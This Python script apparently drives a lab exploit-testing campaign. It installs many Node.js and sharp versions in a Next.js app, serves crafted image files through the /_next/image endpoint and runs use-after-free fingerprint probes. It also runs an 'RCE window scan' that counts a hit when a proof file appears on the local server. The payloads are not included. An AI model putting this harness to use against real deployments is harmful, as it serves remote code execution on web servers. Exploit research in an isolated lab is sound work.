import os, sys, json, subprocess, time, socket, signal, shutil, base64
from urllib.parse import quote
from concurrent.futures import ThreadPoolExecutor

GWS = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
WORK = '/tmp/lnwork'
os.makedirs(WORK, exist_ok=True)
SHARD_IDX = int(sys.argv[1]) if len(sys.argv) > 1 else int(os.environ.get('SHARD', '0'))

def log(m):
    sys.stderr.write(f'[shard {SHARD_IDX}] {m}\n')
    sys.stderr.flush()

all_shards = json.load(open(os.path.join(GWS, 'cells.json')))
cells = all_shards[SHARD_IDX]
log(f'starting with {len(cells)} cells, cpu_count={os.cpu_count()}')

def sh(cmd, timeout=60):
    return subprocess.run(cmd, shell=True, timeout=timeout, capture_output=True, text=True)

def get_node(nv):
    d = f'{WORK}/node-{nv}'
    if not os.path.exists(f'{d}/node-{nv}-linux-x64/bin/node'):
        os.makedirs(d, exist_ok=True)
        r = sh(f'curl -sL --retry 3 https://nodejs.org/dist/{nv}/node-{nv}-linux-x64.tar.xz -o {d}/n.tar.xz && tar -xf {d}/n.tar.xz -C {d}', timeout=180)
        if r.returncode != 0:
            log(f'node download err {nv}: {r.stderr[-200:]}')
    return f'{d}/node-{nv}-linux-x64/bin'

_prep_locks = {}
import threading
_locks_guard = threading.Lock()

def prepare_app(nv, sharp_ver):
    key = f'{nv}_{sharp_ver}'
    with _locks_guard:
        if key not in _prep_locks:
            _prep_locks[key] = threading.Lock()
        lk = _prep_locks[key]
    with lk:
        adir = f'{WORK}/app_{key}'
        if os.path.exists(f'{adir}/.ready'):
            return adir
        tmpdir = f'{adir}_prep_{os.getpid()}'
        if os.path.exists(tmpdir):
            shutil.rmtree(tmpdir, ignore_errors=True)
        os.makedirs(tmpdir)
        bindir = get_node(nv)
        sh(f'tar -xzf {GWS}/lab15_prebuilt.tar.gz -C {tmpdir}', timeout=30)
        open(f'{tmpdir}/package.json', 'w').write(json.dumps({
            "name": "lab15b", "private": True,
            "dependencies": {"next": "15.5.23", "react": "19.2.0", "react-dom": "19.2.0", "sharp": sharp_ver}
        }))
        npmcli = f'{bindir}/../lib/node_modules/npm/bin/npm-cli.js'
        env = dict(os.environ, PATH=f'{bindir}:' + os.environ.get('PATH', ''), NEXT_TELEMETRY_DISABLED='1')
        env['npm_config_cache'] = f'{WORK}/npmcache_{nv}'
        r = subprocess.run([f'{bindir}/node', npmcli, 'install', '--omit=dev', '--no-audit', '--no-fund', '--loglevel=error'], cwd=tmpdir, env=env, capture_output=True, text=True, timeout=240)
        if r.returncode != 0:
            raise RuntimeError(f'npm install {nv} {sharp_ver} failed: {r.stderr[-300:]}')
        open(f'{tmpdir}/.ready', 'w').write('1')
        try:
            os.rename(tmpdir, adir)
        except OSError:
            shutil.rmtree(tmpdir, ignore_errors=True)
        return adir

def free_port():
    s = socket.socket()
    s.bind(('127.0.0.1', 0))
    p = s.getsockname()[1]
    s.close()
    return p

class Server:
    def __init__(self, iso, nv, cpus):
        self.iso = iso
        self.nv = nv
        self.cpus = cpus
        self.port = free_port()
        self.proc = None
        self.logf = open(f'{iso}/srv.log', 'ab')
    def start(self):
        self.stop()
        self.port = free_port()
        bindir = get_node(self.nv)
        env = dict(os.environ, PATH=f'{bindir}:' + os.environ.get('PATH', ''), NEXT_TELEMETRY_DISABLED='1', NODE_ENV='production')
        cmd = [f'{bindir}/node', f'{self.iso}/node_modules/next/dist/bin/next', 'start', '-H', '127.0.0.1', '-p', str(self.port)]
        if self.cpus:
            cmd = ['taskset', '-c', f'0,{int(self.cpus)-1}'] + cmd
        self.proc = subprocess.Popen(cmd, cwd=self.iso, env=env, stdout=self.logf, stderr=self.logf, start_new_session=True)
        t0 = time.time()
        while time.time() - t0 < 20:
            r = sh(f'curl -s -o /tmp/sinfo_{self.port} -w "%{{http_code}}" --max-time 1 http://127.0.0.1:{self.port}/sharpinfo', timeout=2)
            if r.stdout.strip() == '200':
                try:
                    self.sinfo = json.loads(open(f'/tmp/sinfo_{self.port}').read())
                except Exception:
                    self.sinfo = {}
                return True
            time.sleep(0.15)
        self.stop()
        return False
    def alive(self):
        r = sh(f'curl -s -o /dev/null -w "%{{http_code}}" --max-time 1 http://127.0.0.1:{self.port}/sharpinfo', timeout=2)
        return r.stdout.strip() == '200'
    def stop(self):
        if self.proc is not None:
            try: os.killpg(self.proc.pid, signal.SIGKILL)
            except Exception: pass
            try: self.proc.wait(timeout=3)
            except Exception: pass
            self.proc = None

def classify_body(body_path, scode, alive_after):
    try:
        hb = open(body_path, 'rb').read()
    except Exception:
        hb = b''
    if scode == '200':
        if hb[:3] == b'\xff\xd8\xff':
            return f'J:{len(hb)}'
        if hb[:13] == b'<!--ftypavif--':
            return f'R:{len(hb)}'
        return f'200:{len(hb)}'
    if scode == '000' or scode == '':
        return 'CRASH' if not alive_after else 's000_alive'
    return f's{scode}'

def do_cell(c):
    res = {'id': c['id'], 'nv': c['nv'], 'sharp': c['sharp'], 'cpus': c['cpus'], 'fp': {}, 'hits': [], 'rce_trials': []}
    iso = None
    srv = None
    try:
        adir = prepare_app(c['nv'], c['sharp'])
        iso = f'{WORK}/iso_{c["id"]}_{SHARD_IDX}_{os.getpid()}'
        if os.path.exists(iso): shutil.rmtree(iso, ignore_errors=True)
        os.makedirs(iso)
        os.symlink(f'{adir}/node_modules', f'{iso}/node_modules')
        shutil.copytree(f'{adir}/.next', f'{iso}/.next')
        shutil.copytree(f'{adir}/public', f'{iso}/public')
        for rel, b64 in c['pubfiles'].items():
            full = os.path.join(iso, 'public', rel)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            open(full, 'wb').write(base64.b64decode(b64))
        srv = Server(iso, c['nv'], c['cpus'])
        if not srv.start():
            res['err'] = 'initial start failed'
            res['srvlog'] = open(f'{iso}/srv.log').read()[-400:]
            return res
        res['sinfo'] = {'node': srv.sinfo.get('node'), 'sharpPkg': srv.sinfo.get('sharpPkg'), 'libvipsPkg': srv.sinfo.get('libvipsPkg')}
        body_path = f'/tmp/o_{SHARD_IDX}_{os.getpid()}'
        def do_shot(pubname):
            sh(f'rm -rf {iso}/.next/cache/images', timeout=5)
            u = '/' + pubname
            url = f'http://127.0.0.1:{srv.port}/_next/image?url={quote(u, safe="")}&w=64&q=75'
            t0 = time.time()
            r = sh(f'curl -s -o {body_path} -w "%{{http_code}}" --max-time 12 "{url}"', timeout=15)
            dt = round(time.time() - t0, 2)
            scode = r.stdout.strip()
            alive_after = srv.alive() if scode in ('000', '') else True
            cls = classify_body(body_path, scode, alive_after)
            return cls, dt, alive_after

        # Phase A: fingerprint probes
        fp_order = sorted(c['fp_spec'].keys(), key=lambda x: (0 if x.startswith('fp_uaf') or x == 'fp_control.svg' else (1 if x.startswith('fp_x_') else 2), x))
        for fn in fp_order:
            for pf_cleanup in c['shots_rce']:
                try: os.unlink(pf_cleanup['proof'])
                except Exception: pass
            if not srv.alive():
                srv.start()
            cls, dt, alive_after = do_shot(fn)
            res['fp'][fn[:-4]] = cls
            if not alive_after:
                srv.start()

        # Phase B: RCE window scan (ordered by priority)
        hits = []
        tried = 0
        for s in c['shots_rce']:
            if hits and len(hits) >= 4:
                break
            for s2 in c['shots_rce']:
                try: os.unlink(s2['proof'])
                except Exception: pass
            if not srv.alive():
                srv.start()
            cls, dt, alive_after = do_shot(s['pubname'])
            tried += 1
            proof_txt = None
            if os.path.exists(s['proof']):
                proof_txt = open(s['proof']).read()[:80]
                hits.append({'pb': s['pb'], 'proof': proof_txt, 'cls': cls, 'dt': dt})
            if not alive_after:
                srv.start()
            res['rce_trials'].append({'pb': s['pb'], 'cls': cls, 'dt': dt})
        res['hits'] = hits
        res['tried'] = tried
        srv.stop()
        return res
    except Exception as e:
        res['exc'] = str(e)[:300]
        return res
    finally:
        if srv:
            try: srv.stop()
            except Exception: pass

# Run 3 cells concurrently per CI runner (2 CPUs per cell via taskset, 4 cores on GitHub runner -> overlap ok)
# Use 2 workers to keep ports/memory clean
with ThreadPoolExecutor(max_workers=2) as ex:
    for r in ex.map(do_cell, cells):
        print('CELLRES ' + json.dumps(r), flush=True)
        log(f'done {r["id"]} hits={len(r.get("hits", []))} fp_keys={len(r.get("fp", {}))}')
print('WORKER_DONE')
